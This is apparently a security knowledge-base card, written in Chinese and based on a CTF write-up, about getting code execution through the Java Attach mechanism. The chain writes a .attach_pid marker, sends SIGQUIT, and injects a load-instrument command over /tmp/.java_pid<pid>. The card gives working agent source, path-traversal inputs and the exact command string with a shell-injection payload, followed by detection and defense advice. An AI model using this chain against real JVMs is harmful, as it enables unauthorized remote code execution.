---
id: web-java-classloader-java-attach-agentmain-sigquit-load-instrument-rce
title: Java Attach 机制攻击面：手工写 .attach_pid 并 SIGQUIT 触发 Attach Listener，经 /tmp/.java_pid<pid> 发 load instrument 加载 agent JAR 实现 RCE
type: scenario
domain: web
path: web/java/classloader
technique: java-attach-listener-agentmain-load-instrument-rce
tags:
- java
- attach
- jvm
- agentmain
- instrumentation
- sigquit
- classloader
- rce
- ctf
- path-traversal
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V964
  verified_at: '2026-11-18T08:28:45+08:00'
  notes: 已对照原文全文与10张图核对（实际图序：01 Bug#1 saveUserKey .pub 写、02 Bug#3 getUserSocketPath、03 Bug#2 .pub 读、04 SIGQUIT nid=0xb568、05 register/auth ../.attach_pid46439、06 javap 默认构造器、07 register /tmp/pld 十六进制 JAR 504b0304、08 register /tmp/.java_pid46439、09 msgto 发 attach 命令、10 十六进制解码出 flag）：attach 流程（findSocketFile/createAttachFile/SIGQUIT/轮询 socket）、pid=nid-1（0xb568→46439）、load instrument false 协议、512 字节 JAR 裁剪、命令串与原文逐字一致。修正两处目录遍历原语归属：saveUserKey 强制追加 .pub 后缀， 标记实际由 auth 的 socket 文件路径（%s/%s，无后缀）创建，原文“公钥文件写上一级目录”表述不成立；已在原理与步骤 2 更正。dedup_review 成立：与共享 /tmp 容器 attach 卡（前提为已有执行权/直连 socket）、Attach API JVMTI 内存马卡（调用 attach() 主动加载）非同链，属 append_scenario。CTF/机制类无组件版本，affected_versions 为空。未验证点：未复现题目；512 字节 MyProcessor 原文未给完整代码。注：staging notes 的图号映射（04/05/06）与实际不符，仅影响 notes 不影响卡片。原文 staging notes 中 09 图描述与图一致。
url: /docs/web/java/classloader/web-java-classloader-java-attach-agentmain-sigquit-load-instrument-rce/
draft: false
kb_aliases:
- Java Attach 机制利用
- Attach Listener
- .attach_pid
- /tmp/.java_pid
- load instrument
- agentmain
- VirtualMachine.attach 替代
---

## 一句话结论

在无法直接调用 `VirtualMachine.attach(pid)` 的场景下，可以手工复刻 attach 握手：在目标 JVM 的工作目录（或 `/tmp`）写入 `.attach_pid<pid>`，向目标进程发送 `SIGQUIT`，Signal Dispatcher 随即启动 Attach Listener 并创建 `/tmp/.java_pid<pid>` Unix socket；连上该 socket 发送 `load instrument false <agent.jar>=<agentArgs>`，JVM 就会加载 JAR 的 `Agent-Class` 并调用 `agentmain(agentArgs, inst)`，因此在 agent 里对 `agentArgs` 执行 `Runtime.exec` 即可 RCE。某题正是用用户名目录遍历写 `.attach_pid` 与一个 ≤512 字节的 agent JAR，再把命令写进 JVM 的 attach socket 拿到 flag。

## 原理

- **Attach Listener 的两种启动方式**：一是 JVM 启动时带 attach 相关参数；二是由 Signal Dispatcher 线程在收到 `SIGQUIT` 后启动。后者是攻击者可利用的路径：不需要任何 JVM 启动参数，只需要能向进程发信号并放置一个标记文件。
- **`attach()` 的真实流程**（LinuxVirtualMachine 构造函数）：先 `findSocketFile(pid)` 找 `/tmp/.java_pid<pid>`；不存在时 `createAttachFile(pid)` 在目标 cwd（`/proc/<pid>/cwd/.attach_pid<pid>`，失败则 `/tmp/.attach_pid<pid>`）创建 `.attach_pid<pid>`，然后 `sendQuitTo(pid)` 发送 `SIGQUIT`；之后轮询等待 socket 文件出现，再 `connect` 并发送命令。
- **为什么 SIGQUIT 有效**：目标 JVM 的 Signal Dispatcher 收到 `SIGQUIT` 时若发现 `.attach_pid<pid>` 标记存在，就启动 Attach Listener 线程；该线程创建并监听 `/tmp/.java_pid<pid>`，此后任何能连上这个 Unix socket 的进程都可以发送 attach 协议命令。
- **协议与动态加载**：attach 协议以 `1\0` 版本字节开头，`load` 命令格式为 `load instrument false <jar路径>=<agentArgs>`。JVM 按 JAR 内 `META-INF/MANIFEST.MF` 的 `Agent-Class` 找到类并调用其 `agentmain(String agentArgs, Instrumentation inst)`；agentArgs 就是 `=` 之后的字符串，攻击者可在 agentmain 中直接 `Runtime.exec(agentArgs)`。
- **pid 获取**：向目标 JVM 发送 `SIGQUIT` 会打印线程转储，`main` 线程行含 `nid=0x...`；在 Ubuntu 20.04 上进程 pid = nid 十六进制转十进制再减 1（原文 nid=0xb568 → pid 46439）。拿到 pid 才能定位 `.attach_pid<pid>` 与 `/tmp/.java_pid<pid>`。
- **sshlyuxa 的拼图**：题目对 username 只做字符串格式化（`"%s/%s.pub"`、`"%s/%s"`），存在目录遍历，恰好提供三件事：任意 `.pub` 文件写入（≤512 字节，用于写 agent JAR；`saveUserKey` 会强制追加 `.pub` 后缀，不能直接写出 `.attach_pid<pid>`）、任意 `.pub` 读取（读回 flag 文件）、任意路径 Unix socket 创建/写入（`auth` 以 username 为文件名创建监听 socket，可落在上一级目录生成 `.attach_pid<pid>` 标记；`msgto` 则可把数据送进 `/tmp/.java_pid<pid>`）。
- **512 字节 agent JAR**：`agentmain` 只需一行 `Runtime.getRuntime().exec(string)`，但普通 `jar` 打包仍超限；用 7z `-tzip -mx=9` 提高压缩率、`javac -g:none` 去掉调试信息、注解处理器删除编译器自动生成的默认构造器、再用字节码编辑器删除异常表与 pop 指令，最终压到 512 字节内。

## 触发条件

- 目标为 Linux 上的 JVM（attach socket 为 `/tmp/.java_pid<pid>`；Windows 为命名管道，路径不同），且未用 `-XX:+DisableAttachMechanism` 关闭 attach。
- 攻击者能向目标进程发送 `SIGQUIT`（同用户/有权限），且能在目标 JVM 的 cwd 或 `/tmp` 写入 `.attach_pid<pid>`。
- 能找到可写路径写入 agent JAR，并能连接到 `/tmp/.java_pid<pid>` 发送 attach 协议数据（本案例借应用的任意 socket 写）。
- 能取得或推算目标 pid（SIGQUIT 线程转储 nid 推算，或读取 /proc）。

## 利用步骤

1. 触发一次 `SIGQUIT` 拿到线程转储，从 `main` 线程的 `nid` 推算 pid（Ubuntu 20.04：pid = nid 十进制 - 1）。
2. 在目标 JVM 的 cwd（或 `/tmp`）创建 `.attach_pid<pid>`。sshlyuxa 中借 `register ../.attach_pid46439` + `auth ../.attach_pid46439` 完成（`auth` 验证成功后在 socket 目录按 username 创建同名 Unix socket 文件，`../.attach_pid46439` 使其落在上一级目录成为 attach 标记；`register` 负责公钥登记）。
3. 再次发送 `SIGQUIT`，等待 `/tmp/.java_pid<pid>` 出现，确认 Attach Listener 已启动。
4. 制作 agent JAR：类 A 的 `agentmain` 执行 `Runtime.exec(agentArgs)`，MANIFEST 写 `Agent-Class: A`；按 512 字节限制压缩裁剪，写成公钥文件 `/tmp/pld.pub`（`register ../../../../../tmp/pld`）。
5. 注册用户名 `../../../../../tmp/.java_pid46439`，使 `msgto` 的目标 socket 路径解析到 JVM 的 attach socket。
6. 向该 socket 发送十六进制编码的 attach 命令：
   `1\0load\0instrument\0false\0/tmp/pld.pub=sh -c $@|sh . echo /readflag /FLAG>/tmp/flag.pub\0`
   （`load instrument false <jar>=<args>`；args 会被 agentmain 交给 Runtime.exec）。
7. 命令执行后结果写入 `/tmp/flag.pub`，再通过 `msgto ../../../../../tmp/flag` 读取（应用会把 `/tmp/flag.pub` 内容回显）。
8. 若 JAR 或命令失败，检查大小是否 ≤512、MANIFEST 是否正确、`Agent-Class` 是否与类名一致、attach 协议分隔符是否为 NUL。

## PoC

最小 agent：

```java
import java.lang.instrument.Instrumentation;

public class A {
    public static void agentmain(String string, Instrumentation instrumentation) throws Exception {
        java.lang.Runtime.getRuntime().exec(string);
    }
}
```

MANIFEST：

```text
Agent-Class: A
```

压缩与裁剪：

```bash
7z a -tzip -mx=9 agent.jar META-INF/MANIFEST.MF A.class
javac -g:none -processor MyProcessor A.java   # 去掉默认构造器
# 再用字节码编辑器删除异常表相关代码与 pop，压到 512 字节内
```

attach 命令（十六进制编码后发送，`\0` 为 NUL 分隔）：

```text
1\0load\0instrument\0false\0/tmp/pld.pub=sh -c $@|sh . echo /readflag /FLAG>/tmp/flag.pub\0
```

`sh -c $@|sh . echo /readflag /FLAG>/tmp/flag.pub` 的作用：Runtime.exec 按空白切分参数，`>` 是展开后才出现的字符，不是第一层 shell 的重定向；`echo` 把 `/readflag /FLAG>/tmp/flag.pub` 作为文本输出给管道中的第二个 `sh` 再解析，最终执行 `/readflag /FLAG` 并把输出重定向到 `/tmp/flag.pub`。

## 变体与关联

- **JDK 版本差异**：JDK 8/11 的 Linux attach 走 `/tmp/.java_pid<pid>` 与 `.attach_pid<pid>`；Windows 用命名管道；容器内 `/tmp` 共享时同样可达。JDK 9+ 对同一 JVM 内 attach 自身有 `jdk.attach.allowAttachSelf` 限制，但外部进程 attach 不受影响。
- **任意文件写场景**：只要能写 `.attach_pid<pid>` 与一个 agent JAR（不要求 512 字节，正常大小即可）并能与 socket 通信，即可完成同类利用；sshlyuxa 的 512 字节限制只是 CTF 约束。
- **相邻攻击面**：JMX 远程、RMI、JVM TI、`-javaagent` 启动参数、内存马注入等同样可达成 Java 代码执行，但入口与协议不同。
- **与本卡相关的加载机制**：agent JAR 由 JVM 内部 classloader 加载，Agent-Class 的 `agentmain` 在目标 JVM 内执行，属于“不重启进程动态注入代码”的一类。

## 检测与防御

- 启动参数加 `-XX:+DisableAttachMechanism` 关闭 attach（会同时影响 jstack/jmap 等诊断工具，需权衡）。
- 监控目标目录/`/tmp` 出现 `.attach_pid*` 文件、`/tmp/.java_pid*` socket 创建，以及进程收到 `SIGQUIT` 后启动 Attach Listener 的行为（可通过 JVM 日志/审计与 eBPF 监控 signal 与 socket）。
- 应用层修复目录遍历（用户名白名单、拒绝 `../`、规范化路径后校验前缀），禁止用户控制文件名/路径；限制进程对 JVM cwd 与 `/tmp` 的写入。
- 限制 JVM 进程的 Unix socket 访问权限（独立用户/容器隔离），对向 `.java_pid` socket 写入的异常进程告警。
- agent JAR 加载会出现在 JVM 的 class load 日志（`-Xlog:class+load`），可对 `Agent-Class`/`agentmain` 特征做检测。

## 备注

- 原文为某题题解，源码/镜像公开；利用链已在题目环境完整跑通（img10 显示读到 flag）。卡内 flag 用占位符替代。
- 512 字节 JAR 的具体裁剪依赖编译器版本与注解处理器实现，原文只描述步骤未给完整 MyProcessor 代码；复现需按环境调整，卡内已注明。
- 原文目标是 Ubuntu 20.04，pid = nid - 1 的换算随内核/发行版可能不同，需现场核对。
